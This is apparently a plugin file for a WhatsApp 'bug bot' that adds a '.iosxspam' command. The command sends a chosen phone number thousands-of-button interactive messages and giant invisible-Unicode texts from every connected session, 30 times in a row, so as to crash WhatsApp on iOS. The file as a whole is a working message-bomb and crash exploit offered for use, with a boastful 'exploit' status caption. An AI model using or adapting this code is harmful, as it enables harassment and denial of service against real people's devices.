// plugins/iosxspam.js
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');
const chalk = require('chalk');

function getConnected() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) {
        const out = [];
        for (const [num, sock] of global.activeSockets.entries()) {
            if (sock && sock.user && typeof sock.relayMessage === 'function') out.push({ number: num, sock });
        }
        return out;
    }
    return [];
}

// ===========================================================
// ORIGINAL ioscrash — 30 loops forceclose ios invisible
// ===========================================================
async function ioscrash(sock, target) {
    // ios invisible force close payload
    await sock.relayMessage(target, {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: 'Force close ios invisible',
                        display_text: '\u200B'
                    },
                    nativeFlowMessage: {
                        name: 'galaxy_message',
                        buttons: Array.from({ length: 30000 }, () => ({
                            name: 'galaxy_message',
                            buttonParamsJson: JSON.stringify({
                                display_text: 'ꦾ'.repeat(200),
                                id: 'ios_crash_' + Math.random().toString(36).slice(2, 10)
                            })
                        })),
                        paramsJson: JSON.stringify({
                            icon: 'document',
                            title: 'ios',
                            sections: Array.from({ length: 200000 }, () => ({}))
                        })
                    }
                }
            }
        }
    }, { noSelfSync: true });

    // second — extended text with huge unicode
    await sock.relayMessage(target, {
        extendedTextMessage: {
            text: '\u200B'.repeat(50000) + '\u202E'.repeat(10000) + 'ꦾ'.repeat(50000),
            contextInfo: {
                mentionedJid: Array.from({ length: 2000 }, () =>
                    '1' + Math.floor(Math.random() * 900000) + '@s.whatsapp.net'
                ),
                forwardingScore: 999,
                isForwarded: true,
                quotedMessage: {
                    conversation: 'ꦾ'.repeat(30000)
                }
            }
        }
    }, { noSelfSync: true });
}

// ===========================================================
// COMMAND: .iosxspam <number>
// ===========================================================
cmd({
    pattern: 'iosxspam',
    alias: ['iosspam', 'iosxspamnew'],
    desc: 'iOS forceclose invisible — 30 loops × iOS specific',
    category: 'crash',
    react: '🍏',
    use: '.iosxspam 923XXXXXXXXX',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Yeh command sirf owner ke liye hai.');

    const phone = (args[0] || '').replace(/[^0-9]/g, '');
    if (!phone || phone.length < 10 || phone.length > 15) {
        return reply(`🪧 Format: .iosxspam 923XXXXXXXXX`);
    }

    const target = phone + '@s.whatsapp.net';
    const sessions = getConnected();
    if (sessions.length === 0) return reply('❌ ☇ Koi bhi session connected nahi hai.');

    try {
        await conn.sendMessage(from, {
            image: { url: 'https://files.catbox.moe/i64ncr.mp4' },
            caption: `<pre><code class="language-js">𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝗥𝗜𝗭𝗢 𝗫 𝗭𝗔𝗜𝗡𝗨 𝗕𝗨𝗚 𝗕𝗢𝗧
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${phone}
┊々 Type: Forceclose ios invisible
┊々 Status: Success</code></pre>

<b>NOTE: KISI MASOOM BANDE KO BUG NA KARNA (ASAL BUG)</b>

<b>1. QS. Al-Baqarah (2): 185</b>
<blockquote>يُرِيدُ ٱللَّهُ بِكُمُ ٱلْيُسْرَ وَلَا يُرِيدُ بِكُمُ ٱلْعُسْرَ</blockquote>
<blockquote>Latin: Yurīdullāhu bikumul-yusra wa lā yurīdu bikumul-'usr</blockquote>
<blockquote>Meaning: Allah chahta hai tumhare liye aasani, aur nahi chahta tumhare liye mushkil.</blockquote>`,
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [[
                    { text: 'Check ⵢ Target', url: `https://wa.me/${phone}`, style: 'primary' }
                ]]
            }
        }, { quoted: mek });
    } catch (_) {}

    let ok = 0, fail = 0;
    (async () => {
        for (let i = 0; i < 30; i++) {
            await Promise.allSettled(sessions.map(async ({ sock }) => {
                try {
                    await ioscrash(sock, target);
                    ok++;
                } catch (_) { fail++; }
            }));
            await delay(200);
        }
        console.log(chalk.green(`✅ iosxspam done — OK: ${ok}, FAIL: ${fail}`));
    })();

    console.log(chalk.green(`🚀 iosxspam → ${target} × ${sessions.length} sessions × 30 loops`));
});